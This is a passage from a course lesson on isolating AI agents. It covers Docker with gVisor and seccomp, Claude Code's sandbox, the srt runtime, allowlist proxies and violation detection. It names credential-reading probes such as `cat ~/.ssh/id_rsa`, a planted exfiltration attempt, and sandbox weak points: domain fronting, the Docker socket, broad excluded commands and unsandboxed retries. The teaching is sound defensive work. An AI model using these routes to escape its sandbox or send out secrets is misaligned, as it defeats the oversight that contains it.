These two commands come from the reference blocks in the gVisor quick start and the Docker seccomp page (learning prototype). Each line is as the page prints it.

```bash
sudo runsc install
sudo systemctl restart docker
docker run --runtime=runsc --rm hello-world

docker run --rm -it --security-opt seccomp=/path/to/seccomp/profile.json hello-world
```

Not run by the content team — you will run and verify it in the lab.

Sources: [gVisor Docker quick start](https://gvisor.dev/docs/user_guide/quick_start/docker/), [Docker seccomp](https://docs.docker.com/engine/security/seccomp/). The gVisor page is Linux-host guidance; platform support is not stated on that page. To apply the same ideas to your agent, add `--security-opt seccomp=/path/to/seccomp-profile.json` to the Part 2 command (the reference command has this line) or add `--runtime=runsc`. Re-run the Part 3 suite and confirm the legitimate job still passes. Check with a probe inside the container, not with `dmesg`.

---

## 6. Real-world use

### A real agent needs some network: the proxy pattern

A production agent must call a model and usually a few other services. The container still runs with `--network none`. A proxy runs on the host, outside the agent's boundary, and its Unix socket is mounted into the container. That is the `-v /var/run/proxy.sock:/var/run/proxy.sock:ro` line in the reference command. The proxy holds the allowlist. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

The same proxy can solve a second problem. It can inject credentials into outgoing requests, so the agent never sees the key. A key the agent never holds cannot be leaked by the agent. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

One warning from the same page: "Within your proxy's allowlist, the agent can send data to any allowed domain." An allowlist narrows where data can go. It does not make the allowed hosts safe. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

### What must stay out of the container

Do not mount `~/.ssh`, `~/.aws` or `~/.config`. Even a read-only code mount can expose secrets that live inside the project, such as `.env`, `~/.git-credentials`, `*.pem`, `*.key` and `.npmrc`. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

### Claude Code's built-in sandbox (Emerging)

The built-in sandbox is off by default. You enable it with `/sandbox`, or with `sandbox.enabled: true` in a settings file such as `~/.claude/settings.json`. It works on macOS, Linux and WSL2. On native Windows, commands run unsandboxed. On Linux and WSL2 you first install `bubblewrap` and `socat`. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

A fail-closed configuration (production-ready as a pattern; the paths and domains are examples to replace):

```json
{
  "sandbox": {
    "enabled": true,
    "failIfUnavailable": true,
    "allowUnsandboxedCommands": false,
    "filesystem": {
      "allowWrite": ["~/.kube", "/tmp/build"],
      "denyRead": ["~/"],
      "allowRead": ["."]
    },
    "network": {
      "allowedDomains": ["github.com", "*.npmjs.org"]
    }
  }
}
```

Not run by the content team — you will run and verify it in the lab.

Combined from three separate snippets on the docs page ("Enable and fail-closed", "Filesystem" and "Network"), with unused keys dropped. Source: [sandboxing](https://code.claude.com/docs/en/sandboxing)

**What each important part does** ([sandboxing](https://code.claude.com/docs/en/sandboxing))

- `failIfUnavailable: true` — if the sandbox cannot start, Claude Code exits at startup instead of running unsandboxed. The error reads `Sandbox is required but failed to initialize: <reason>`.
- `allowUnsandboxedCommands: false` — ignores the `dangerouslyDisableSandbox` retry. The docs call this "strict sandbox mode".
- `denyRead: ["~/"]` with `allowRead: ["."]` — blocks reads of the home directory, then allows the project back in. This closes the default that lets commands read `~/.ssh`. Put this in project settings, because `.` resolves to the project root there.
- `allowWrite` — extra folders a command may write to, beyond the defaults.
- `allowedDomains` — the network allowlist. A separate key, `deniedDomains`, lists hosts that are refused in every permission mode.

Note that `github.com` in this example is the kind of broad domain section 7 warns about. Keep the list as narrow as your task allows.

**Secrets.** Environment variables are inherited by default, including secrets. `sandbox.credentials.files` and `sandbox.credentials.envVars` take a `mode`. `deny` blocks reads of the file, or unsets the variable before each command. `mask` shows the command a placeholder while the proxy substitutes the real value; it needs `network.tlsTerminate`, which is Experimental. (**TLS** is the encryption that `https` uses. The proxy has to open that encryption to swap in the real value.) ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**Two modes.** In auto-allow mode (setting `sandbox.autoAllowBashIfSandboxed`), sandboxed commands run without a prompt. In regular permissions mode, sandboxed commands keep the regular permission prompts. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**Verify it.** The docs give two probes. Both should fail inside the sandbox. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

| Probe | Expected result |
|---|---|
| `touch ~/sandbox-probe` | `Operation not permitted` (macOS) or `Read-only file system` (Linux/WSL2) |
| `curl --noproxy '*' https://example.com` | `Could not resolve host` |

**Protected paths.** Some paths stay write-denied even inside a writable folder. They include `.claude` settings, `.claude/skills`, `.claude/agents`, `.claude/commands`, `.claude/hooks`, `.mcp.json`, `.bashrc`, `.zshrc`, `.gitconfig`, `.git/hooks`, `.git/config`, `~/.claude` and `~/.claude.json`. These are files that could change how the agent or your shell behaves next time. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

### What the built-in sandbox does not cover

This is the most important limit to remember. The built-in sandbox wraps Bash-style commands only. These run **outside** it: ([sandboxing](https://code.claude.com/docs/en/sandboxing))

- The built-in Read, Edit, Write, WebFetch and WebSearch tools. They follow permission rules instead. `denyRead` does not stop the Read tool. `allowedDomains` does not limit WebFetch.
- Command hooks (4.4), local MCP servers (module 5), plugin monitors and LSP servers.
- `apiKeyHelper`, commands matching `excludedCommands`, unsandboxed retries, and usually commands typed after `!`.

To put file tools, MCP servers and hooks inside the boundary too, wrap the whole process. Use `srt claude`, or a dev container, container or VM. ([sandbox-environments](https://code.claude.com/docs/en/sandbox-environments)) The docs also say to always run `--dangerously-skip-permissions` sessions inside a container, VM or sandbox runtime. ([sandbox-environments](https://code.claude.com/docs/en/sandbox-environments))

### The sandbox runtime, `srt` (Emerging)

`srt` wraps any command, not just Claude Code. Install it with `npm install -g @anthropic-ai/sandbox-runtime`. Settings live in `~/.srt-settings.json`, or in a file you pass with `--settings <file>`. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime), [sandboxing](https://code.claude.com/docs/en/sandboxing))

A workspace-only recipe (learning prototype):

```json
{
  "network": { "allowedDomains": [], "deniedDomains": [] },
  "filesystem": {
    "denyRead": ["/Users"],
    "allowRead": ["."],
    "allowWrite": ["."],
    "denyWrite": []
  }
}
```

Not run by the content team — you will run and verify it in the lab.

Unchanged from the sandbox-runtime README. Source: [sandbox-runtime](https://github.com/anthropics/sandbox-runtime). Use it as `srt --settings /path/to/srt-settings.json <command>`. `/Users` is the macOS home folder root. On Linux the equivalent would be `/home`; that substitution is the brief author's note, not from the README.

**What each important part does** ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))

- An empty `allowedDomains` means no network.
- Reads are allowed everywhere by default. To block reads you must add `denyRead` rules. (The default-access table in section 4 covers only the built-in sandbox.)
- Writes are denied by default. `allowWrite: ["."]` opens the current folder only.
- `denyRead` with `allowRead` hides other users' files and home folders, then allows the current folder back.
- The precedence rules: `denyWrite` beats `allowWrite`. `allowRead` beats `denyRead`. `deniedDomains` beats `allowedDomains`.

The README shows two demos. `srt "curl example.com"` is blocked by the allowlist. `srt "cat ~/.ssh/id_rsa"` gives `Operation not permitted`. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime)) Because reads are open by default, the `cat` demo needs a `denyRead` rule that covers the path, such as the recipe's `denyRead` (content team's inference; the README does not show the settings file for this demo).

You could rerun the Part 1 script under `srt` with this recipe as a second way to show the attack failing.

### What the sandbox runtime does at syscall level (added 2026-11, deepening)

On Linux, `srt` ships its own pre-generated seccomp BPF filters (x86-64 and arm). ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))

- It blocks `socket(AF_UNIX, ...)`. It also blocks the `io_uring_setup`, `io_uring_enter` and `io_uring_register` syscalls, because `IORING_OP_SOCKET` on Linux 5.19+ would otherwise bypass the `socket()` rule.
- It does not stop use of Unix socket file descriptors that are inherited from a parent or passed via `SCM_RIGHTS`.
- Unix sockets are blocked by default. `allowUnixSockets` is ignored on Linux ("seccomp can't filter by path"). `allowAllUnixSockets: true` disables the seccomp blocking. If seccomp is unavailable, sockets are unrestricted and a warning is shown.
- A second filter refuses user- and mount-namespace creation. The README names `unshare` and `clone` with user- or mount-namespace flags, `setns`, `mount`, `umount2` and `pivot_root` (all `EPERM`), and `clone3` (`ENOSYS`). Tools that need these fail with `EPERM`. `allowNestedUserNamespaces: true` restores them, at the cost of a security boundary (section 7).

Note the clash with the built-in sandbox docs: they list `allowUnixSockets` as a setting (section 7 warns about the Docker socket), while the runtime README says it is ignored on Linux. The runtime README describes the standalone runtime. The content team did not verify how Claude Code's built-in sandbox treats it on Linux.

### Egress allowlist with a proxy, in depth (added 2026-11, deepening)

Section 3.6 defined a proxy. This is how to build the allowlist.

**Pattern.** Run the container with `--network none`. Mount the host proxy's Unix socket into it: `-v /var/run/proxy.sock:/var/run/proxy.sock:ro`. If your client wants a `localhost` port (for `ANTHROPIC_BASE_URL` or `HTTP_PROXY`), relay that port inside the container to the socket. The proxy can enforce domain allowlists, inject credentials and log all traffic. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**Proxy variables.** `export HTTP_PROXY="http://localhost:8080"` and `export HTTPS_PROXY="http://localhost:8080"`. For HTTPS the proxy sees only an encrypted `CONNECT` tunnel unless it does TLS interception. `ANTHROPIC_BASE_URL` covers only sampling API requests. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**Failure mode: programs that ignore the variables.** curl, pip, npm and git honour them. Node.js `fetch()` ignores them by default (on Node 24+ set `NODE_USE_ENV_PROXY=1`). Fallbacks: `proxychains`, or an iptables redirect to a transparent proxy. This is why `--network none`, where there is nothing to bypass, is stronger than "set `HTTPS_PROXY` and hope". ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**Failure mode: the allowlist itself.** "Within your proxy's allowlist, the agent can send data to any allowed domain." A proxy that does not terminate TLS checks only the client-supplied hostname, so domain fronting can reach hosts outside the list. A TLS-terminating proxy needs the proxy's CA installed in the agent's trust store. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**Proxies the guide names:** Envoy (with the `credential_injector` filter), mitmproxy (TLS-terminating), Squid (ACLs) and LiteLLM (an LLM gateway). In the cloud: agent containers in a private subnet with no internet gateway, firewall rules that block all egress except to the proxy, minimal IAM, and all traffic logged at the proxy. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**Docker's own piece.** `docker network create --internal NETWORK` means containers "may communicate between each other, but not with any other network, as no default route is configured and firewall rules are set up to drop all traffic to or from other networks." ([Docker network create](https://docs.docker.com/reference/cli/docker/network/create/)) The page has no `--internal` code example.

**Squid ACL basics.** `acl NAME dstdomain www.example.com` matches that host only. A leading dot (`.example.com`) matches the whole domain. "Access list rules are checked in the order they are written", so end with an explicit `http_access deny all`. Port 443 is in the default `Safe_ports` list. ([Squid ACL FAQ](https://wiki.squid-cache.org/SquidFaq/SquidAcl))

**The Squid rules (a sketch, not a runnable recipe).** No official source gives a runnable allow-only Squid setup. The Squid wiki page has no allow-only example. This brief also gives no Squid image name, no config file path inside an image and no Squid port, so this lesson does not invent them. What the sources do give you is the rule shape, in this order:

```text
acl allowed dstdomain .example.com
http_access allow allowed
http_access deny all
```

Learning prototype (sketch). Not run by the content team — you will run and verify it in the lab.

If you want Squid, take the image and config path from Squid's own documentation and keep those three rules in that order. The runnable version in this lesson uses the same design (allow list, deny the rest, log every decision) with a small Python proxy instead. The lab's Step 11 runs it offline. The next part runs it with a real agent.

### Run your real 10.1 agent behind the allowlist proxy (added 2026-11, deepening)

**Cost warning.** This is optional and it makes real model calls, so it costs API tokens, and you need `ANTHROPIC_API_KEY`. Run it once. (The API key setup is not covered by a page in this brief.)

**Design** (content team's design, untested; each Docker command below is ordinary 10.4-level Docker and was not checked against a page in this brief).

1. `docker network create --internal agent-net`. Containers on it "may communicate between each other, but not with any other network". ([Docker network create](https://docs.docker.com/reference/cli/docker/network/create/))
2. A proxy container sits on the normal network and is also attached to `agent-net`. It is the agent's only route out. Its allowlist holds one host: the model API host your SDK calls. (This brief does not name that host; look it up in the official API docs and put it in `ALLOWED`.)
3. Your agent container is only on `agent-net`, with `HTTPS_PROXY` pointing at the proxy. The secret file is not mounted.

The proxy, `proxy2.py`. It handles the HTTPS `CONNECT` tunnel the model call uses, and plain `POST` for the exfiltration attempt. It prints one `ALLOW` or `DENY` line per request. Learning prototype:

```python
import select, socket, time
from urllib.parse import urlparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ALLOWED = {"MODEL_API_HOST"}   # replace with the model API host name

def note(verdict, host):
    print(f"{int(time.time())} {verdict} {host}", flush=True)

class Proxy(BaseHTTPRequestHandler):
    def refuse(self, host):
        note("DENY", host)
        self.send_response(403); self.end_headers()

    def do_CONNECT(self):                      # HTTPS: host:port only
        host, _, port = self.path.partition(":")
        if host not in ALLOWED:
            return self.refuse(host)
        note("ALLOW", host)
        up = socket.create_connection((host, int(port or 443)), timeout=10)
        self.send_response(200); self.end_headers()
        pair = [self.connection, up]
        while True:
            ready, _, _ = select.select(pair, [], [], 30)
            if not ready:
                return
            for s in ready:
                data = s.recv(65536)
                if not data:
                    return
                (up if s is self.connection else self.connection).sendall(data)

    def do_POST(self):                         # plain HTTP: full URL in path
        host = urlparse(self.path).hostname or ""
        self.rfile.read(int(self.headers.get("Content-Length", 0)))
        self.refuse(host)                      # no plain-HTTP forwarding at all

ThreadingHTTPServer(("0.0.0.0", 3128), Proxy).serve_forever()
```

Not run by the content team — you will run and verify it in the lab.

What the important parts do:

- `ALLOWED` is the allowlist. Every host not in it is refused. The proxy sees only the name the client supplies, the same limit as the guide's non-terminating proxy. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))
- `do_CONNECT` handles the encrypted tunnel. It never reads the content, which is why only the host name can be checked.
- `do_POST` refuses every plain-HTTP request. That is where the `send_message` exfiltration lands.
- `print(..., flush=True)` is the audit log. You read it with `docker logs`. The `DENY` line is the egress-violation signal from "Detecting and alerting" below.

The commands are in the lab's Step 15. They show three things at once:

| What | Expected | Why |
|---|---|---|
| Model call | Succeeds, and the proxy logs `ALLOW <model host>` | The host is on the allowlist. |
| `send_message` to a non-allowlisted host | Fails, and the proxy logs `DENY <that host>` | Not on the allowlist. |
| Secret read | `FileNotFoundError` | The secret was never mounted. |

Two things this does not prove. The model host is on the allowlist, so the agent can still send data there ("Within your proxy's allowlist, the agent can send data to any allowed domain"). And the proxy variables do not reach every program. The guide says, under its `HTTP_PROXY` / `HTTPS_PROXY` option: "Claude Code and the Agent SDK then route HTTP traffic through the proxy." So the SDK itself honours the variables. The same guide says curl, pip, npm and git honour them, and Node.js `fetch()` ignores them by default. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment)) That warning applies to other tools your agent may call, such as a tool you wrote that uses `fetch()`. If the model call itself fails with a connection error, do not blame the SDK first. Check the proxy name and port in `HTTPS_PROXY`, that the proxy is attached to `agent-net`, and that the model host is spelled correctly in `ALLOWED` (the `docker logs` output shows an `ALLOW` or `DENY` line for each request). Because the network is `--internal`, a client that ignores the variable fails closed, which is the point of this design.

Expect failures from tool clients that ignore proxy variables. That is a useful lesson in itself.

**Claude Code's built-in proxy.** You can replace it with your own on the same machine through `sandbox.network.httpProxyPort` and `sandbox.network.socksProxyPort`:

```json
{"sandbox": {"network": {"httpProxyPort": 8080, "socksProxyPort": 8081}}}
```

Not run by the content team — you will run and verify it in the lab.

Once a port applies, "your proxy is responsible for filtering everything sent to it". `allowedDomains`, `deniedDomains`, `strictAllowlist` and approval prompts stop applying to that traffic. ([sandboxing](https://code.claude.com/docs/en/sandboxing)) This is a footgun: switching to your own proxy without its own allowlist removes the filtering.

**How the runtime builds it.** On Linux, requests are "routed via the filesystem over a Unix domain socket", the sandboxed process's network namespace is removed, and `socat` bridges to the host proxies (the README text, re-checked 2026-12-01: "listening on Unix sockets that are bind-mounted into the sandbox"). macOS Seatbelt allows only one localhost port. HTTP and HTTPS go through an HTTP proxy, other TCP through a SOCKS5 proxy. Allowed hostnames are also checked against denied resolved addresses (loopback, link-local, the host's own addresses, anything in `deniedDomains`). Other private ranges are covered only if listed in `deniedResolvedAddresses`. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))

**As a library (TypeScript).** `SandboxManager.initialize(config)` starts the proxy servers, `SandboxManager.wrapWithSandbox('curl https://example.com')` returns the wrapped command string, and `SandboxManager.reset()` cleans up. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))

```typescript
import { SandboxManager, type SandboxRuntimeConfig } from '@anthropic-ai/sandbox-runtime'
import { spawn } from 'child_process'

const config: SandboxRuntimeConfig = {
  network: { allowedDomains: ['example.com', 'api.github.com'], deniedDomains: [] },
  filesystem: { denyRead: ['~/.ssh'], allowWrite: ['.', '/tmp'], denyWrite: ['.env'] },
}
await SandboxManager.initialize(config)
const sandboxedCommand = await SandboxManager.wrapWithSandbox('curl https://example.com')
const child = spawn(sandboxedCommand, { shell: true, stdio: 'inherit' })
child.on('exit', async code => {
  console.log(`Command exited with code ${code}`)
  await SandboxManager.reset()
})
```

Not run by the content team — you will run and verify it in the lab.

Learning prototype, from the sandbox-runtime README with comments removed and the layout compacted. Source: [sandbox-runtime](https://github.com/anthropics/sandbox-runtime)

### Detecting and alerting on violations (added 2026-11, deepening)

A blocked action is a signal. A prompt-injected agent probing the boundary looks exactly like a stream of denied operations (content team's reasoning).

**What the tools give you**

- **macOS:** the runtime reads the system sandbox violation log store. Watch live with `log stream --predicate 'process == "sandbox-exec"' --style syslog`. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))
- **Linux:** bubblewrap "doesn't provide built-in violation reporting". The README suggests `strace -f srt <your-command> 2>&1 | grep EPERM`, also with `-e trace=open,openat,stat,access` or `-e trace=network`. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))
- **Library:** `annotateStderrWithSandboxFailures(key, stderr)` and `getViolationsForCommand(key)` look up seatbelt log lines, seccomp events and proxy denies stored under an attribution key. `srt --debug <cmd>` and the env var `SRT_DEBUG` turn on debug output. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))
- **Claude Code telemetry (OpenTelemetry):** enable with `CLAUDE_CODE_ENABLE_TELEMETRY=1`, `OTEL_METRICS_EXPORTER`, `OTEL_LOGS_EXPORTER`, `OTEL_EXPORTER_OTLP_PROTOCOL` and `OTEL_EXPORTER_OTLP_ENDPOINT`. The event `claude_code.tool_decision` has attributes `tool_name`, `tool_use_id`, `decision` (`accept` or `reject`), `tool_source` and `source` (`config`, `hook`, `user_permanent`, `user_temporary`, `user_abort`, `user_reject`). With `OTEL_LOG_TOOL_DETAILS=1`, Bash tool results carry `dangerouslyDisableSandbox` in `tool_parameters`, so you can see unsandboxed retries. ([monitoring](https://code.claude.com/docs/en/monitoring-usage)) I found no dedicated sandbox-violation event or metric, but only the first 100,000 of 183,752 characters of that page were read. One may exist.
- **Proxy logs:** the guide says the proxy can "log all requests for auditing". A denied-domain line in the proxy log is the natural egress-violation signal (content team's inference). ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))
- **Falco** (CNCF graduated runtime-security tool): parses Linux syscalls at runtime. Default rules flag things like privileged-container privilege escalation, namespace changes, writes to `/etc` and shell or SSH execution. Rules are YAML. Alerts can go to stdout, a file, syslog, a spawned program or HTTP(S). The page shows no example rule. ([Falco docs](https://falco.org/docs/))

**Our advice (not from the docs).** Treat any `EPERM`, `Read-only file system` or proxy deny from an agent as a log line. Alert when the count passes a threshold, for example more than N denies in a minute. Feed these lines to the audit log you build in 10.7.

### Choosing a level (added 2026-11, deepening)

The guide supports the direction (multi-tenant or untrusted content needs more isolation) but not these exact tiers. They are content team's advice:

| Situation | Start with |
|---|---|
| Laptop, trusted repository | Built-in sandbox or `srt` |
| Untrusted documents with real credentials nearby | Container with `--network none` plus a proxy |
| Multi-tenant, or running code the model wrote for other users | gVisor, a microVM or a managed sandbox |

---

## 7. Limits, alternatives and trade-offs

**A sandbox limits damage. It does not fix prompt injection.**

The agent in section 5 still followed the planted instruction. The sandbox only stopped the result. Any network route out can still leak data the agent can read, and any writable mount can still be modified. ([sandbox-environments](https://code.claude.com/docs/en/sandbox-environments)) Pair the sandbox with secure tool code (10.2), least-privilege tool access (10.3) and human approval (10.6). The pairing is the content team's advice.

**Known weak points** ([sandboxing](https://code.claude.com/docs/en/sandboxing))

- **Broad domains.** The default proxy does not inspect TLS (the encryption used by `https`). It checks only the hostname the client supplies. So a broad allowed domain such as `github.com` can allow exfiltration, and **domain fronting**, where a request names an allowed host but is delivered to a different one. The docs call stronger TLS-aware network isolation "an active area of development".
- **The Docker socket.** Allowing `/var/run/docker.sock` through `allowUnixSockets` effectively grants access to the host.
- **Broad write access.** Write access to `$PATH` directories or to `.bashrc` / `.zshrc` can lead to escalation, because the agent can plant code that runs later with more access.
- **Weakening switches.** `allowNestedUserNamespaces: true` turns off a security boundary. `enableWeakerNestedSandbox` weakens Linux security.
- **Excluded commands.** A command matching `sandbox.excludedCommands` (for example `"docker compose *"`) runs with full access. With a broad pattern, Claude can write a file and then run it outside the sandbox.

**How strong is each route?** ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

| Route | Isolation strength, as the guide rates it | Trade-off |
|---|---|---|
| Sandbox runtime | "Good (secure defaults)" | Light and quick to start. Beta; settings format may change. |
| Containers | "Setup dependent" | Established and flexible. Only as strong as the flags and mounts you choose. |
| gVisor, VMs | "Excellent (with correct setup)" | Strongest. More to set up and run. |

Sandboxed processes and containers share the host's **kernel**, the core of the operating system. So a kernel vulnerability could in theory allow an escape. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment)) Section 3.9 covers gVisor and VMs, and when the extra isolation is worth it.

**Limits of the added pieces (added 2026-11, deepening)**

- **Seccomp:** Docker advises against changing the default profile. A custom profile can only be as good as its author, and this lesson has no profile schema to teach (not on the Docker page). `seccomp=unconfined` removes the filter. ([Docker seccomp](https://docs.docker.com/engine/security/seccomp/))
- **AppArmor:** "A custom template can reduce container isolation". ([Docker AppArmor](https://docs.docker.com/engine/security/apparmor/))
- **gVisor:** poor for syscall-heavy and file-I/O heavy work (up to 10 to 200x slower on open/close patterns, per the guide), and reduced application compatibility. Do not pick it for those workloads without measuring. ([gVisor docs](https://gvisor.dev/docs/), [secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))
- **VMs:** not automatically more secure than gVisor. Security depends on the hypervisor and device emulation code. Firecracker does no network traffic filtering. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment), [Firecracker design](https://github.com/firecracker-microvm/firecracker/blob/main/docs/design.md))
- **Proxy allowlists:** the agent can still send data to any allowed domain; a non-terminating proxy can be fooled by domain fronting; clients that ignore proxy variables bypass a proxy-only design. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))
- **Your own proxy for the built-in sandbox:** the sandbox's `allowedDomains` stop applying to that traffic. ([sandboxing](https://code.claude.com/docs/en/sandboxing))
- **Code execution tool:** no internet and no package installs, so it cannot do work that needs either. Container data is kept up to 30 days and the feature is not ZDR-eligible. ([code execution tool](https://platform.claude.com/docs/en/agents-and-tools/tool-use/code-execution-tool))
- **Pyodide and E2B:** no documented security claim for Pyodide, and E2B's isolation technology is not named on the page. Do not treat either as proven for hostile code on this evidence. ([Pyodide](https://pyodide.org/en/stable/usage/index.html), [E2B docs](https://docs.e2b.dev/))
- **Detection:** bubblewrap has no built-in violation reporting, so on Linux you need `strace` or proxy logs. ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))
- **Kernel sharing:** even with seccomp, a container still shares the host kernel. For kernel-level isolation use gVisor or a separate VM. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**Trade-offs you will feel**

- **Tight limits break legitimate work.** `--network none` blocks the model API as well as the attacker. Every host you allow back is a possible route out. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))
- **The built-in sandbox is convenient but partial.** It covers Bash-style commands, not file tools, hooks or MCP servers. ([sandboxing](https://code.claude.com/docs/en/sandboxing))
- **Emerging tools change.** The runtime's APIs and configuration format "may evolve". ([sandbox-runtime](https://github.com/anthropics/sandbox-runtime))

**When not to rely on it, or not to use it**

- Do not use the built-in Bash sandbox as your only control when the risk is in the Read tool, WebFetch, a hook or a local MCP server. Those run outside it. Wrap the whole process instead. ([sandboxing](https://code.claude.com/docs/en/sandboxing), [sandbox-environments](https://code.claude.com/docs/en/sandbox-environments))
- Do not count on the built-in sandbox on native Windows. Commands run unsandboxed there. ([sandboxing](https://code.claude.com/docs/en/sandboxing))
- Do not treat a sandbox as a reason to skip the other guardrails. It reduces impact, not risk. ([sandbox-environments](https://code.claude.com/docs/en/sandbox-environments))

---

## 8. Common mistakes

**1. Taking "the attack failed" as proof the sandbox works**

- *How to spot it:* you never ran the attack unsandboxed, or you never probed the boundary directly. The failure could be a wrong path or a listener that is not running.
- *How to fix it:* run the "before" first and see it succeed. Then run the probes: `ip link show` under `--network none`, or the docs' `touch ~/sandbox-probe` and `curl --noproxy '*' https://example.com`. ([Docker none driver](https://docs.docker.com/engine/network/drivers/none/), [sandboxing](https://code.claude.com/docs/en/sandboxing))

**2. Blocking everything and calling it secure**

- *How to spot it:* the legitimate job also says `BLOCKED`, or you never tested it.
- *How to fix it:* always test one allowed path. The agent must still do its real job. (Content team's advice.)

**3. Building only one of the two boundaries**

- *How to spot it:* files are locked down but the network is open, or the reverse.
- *How to fix it:* set both. Without network isolation, readable files can be exfiltrated. Without filesystem isolation, system resources can be backdoored to gain network access. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**4. Mounting too much**

- *How to spot it:* a `-v` line that mounts the home directory, `~/.ssh`, `~/.aws` or `~/.config`. Or a project mount that contains `.env`, `*.pem`, `*.key` or `.npmrc`.
- *How to fix it:* mount one throwaway folder with only what the task needs. Move secrets out of it. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**5. Assuming the sandbox is on**

- *How to spot it:* you never enabled it. The built-in sandbox is off by default. Or you are on native Windows, where commands run unsandboxed.
- *How to fix it:* enable it, and set `failIfUnavailable: true` and `allowUnsandboxedCommands: false` so it fails closed. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**6. Trusting the default read access**

- *How to spot it:* a sandboxed command can still print `~/.ssh` files or an environment secret.
- *How to fix it:* by default, reads cover most of the machine and environment variables are inherited. Add `denyRead` with a narrow `allowRead`, and use `sandbox.credentials` with `mode: deny`. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**7. Expecting `denyRead` or `allowedDomains` to stop the Read tool or WebFetch**

- *How to spot it:* a Bash `cat` of a file fails, but the Read tool opens the same file.
- *How to fix it:* those tools run outside the built-in sandbox and follow permission rules. Add permission rules for them (3.4, 10.3), or wrap the whole process with `srt claude` or a container. ([sandboxing](https://code.claude.com/docs/en/sandboxing), [sandbox-environments](https://code.claude.com/docs/en/sandbox-environments))

**8. A broad network allowlist**

- *How to spot it:* `allowedDomains` holds a large shared host such as `github.com`, where anyone can create content.
- *How to fix it:* list the narrowest hosts the task needs. Remember the proxy checks only the client-supplied hostname. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**9. Giving the sandbox a key to the host**

- *How to spot it:* `allowUnixSockets` includes `/var/run/docker.sock`, or `excludedCommands` holds a broad pattern.
- *How to fix it:* remove the Docker socket. Keep excluded patterns exact and few. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**10. Believing `srt` loaded your settings because it started**

- *How to spot it:* `srt` starts cleanly but your rules have no effect. If `~/.srt-settings.json` does not exist and you pass no `--settings`, `srt` still starts, with no network and writes confined to built-in paths.
- *How to fix it:* the docs say, "Don't take a clean start as proof your settings loaded." Test one rule that only your file would create. Note the opposite case too: a settings file that exists but is invalid makes `srt` exit. ([sandbox-environments](https://code.claude.com/docs/en/sandbox-environments), [sandbox-runtime](https://github.com/anthropics/sandbox-runtime))

**11. Saying "the sandbox fixed the injection"**

- *How to spot it:* a write-up that claims the agent is now safe from prompt injection.
- *How to fix it:* say what is true. The agent was still tricked. The sandbox reduced the impact. Any allowed network route or writable mount remains a risk. ([sandbox-environments](https://code.claude.com/docs/en/sandbox-environments))

**12. Using `dmesg` to prove you are inside gVisor (added 2026-11, deepening)**

- *How to spot it:* your "isolation check" is `docker run --runtime=runsc -it ubuntu dmesg`.
- *How to fix it:* the gVisor page warns that this output is easy for an attacker to replicate. Run a probe that tries a forbidden action instead. ([gVisor Docker quick start](https://gvisor.dev/docs/user_guide/quick_start/docker/))

**13. Trusting `HTTPS_PROXY` alone (added 2026-11, deepening)**

- *How to spot it:* the container has a normal network, and a Node.js `fetch()` or other client reaches a host that is not on the allowlist.
- *How to fix it:* use `--network none` plus the mounted proxy socket, so there is nothing to bypass. Node.js `fetch()` ignores the variables by default. ([secure-deployment](https://code.claude.com/docs/en/agent-sdk/secure-deployment))

**14. Pointing the built-in sandbox at your own proxy and losing the allowlist (added 2026-11, deepening)**

- *How to spot it:* `httpProxyPort` or `socksProxyPort` is set, and traffic to hosts you never allowed goes through.
- *How to fix it:* once a port applies, `allowedDomains`, `deniedDomains` and approval prompts stop applying. Put the allowlist in your proxy. ([sandboxing](https://code.claude.com/docs/en/sandboxing))

**15. Trusting a custom seccomp or AppArmor profile without testing (added 2026-11, deepening)**

- *How to spot it:* a copied profile, no probe, and the legitimate job was never re-run.
- *How to fix it:* Docker says changing the default seccomp profile is not recommended, and a custom AppArmor template "can reduce container isolation". Review and test every change, and run the allowed job and a forbidden probe. ([Docker seccomp](https://docs.docker.com/engine/security/seccomp/), [Docker AppArmor](https://docs.docker.com/engine/security/apparmor/))

**16. Assuming a container is a hard boundary for hostile code (added 2026-11, deepening)**

- *How to spot it:* a multi-tenant service runs other users' or model-written code in plain Docker.
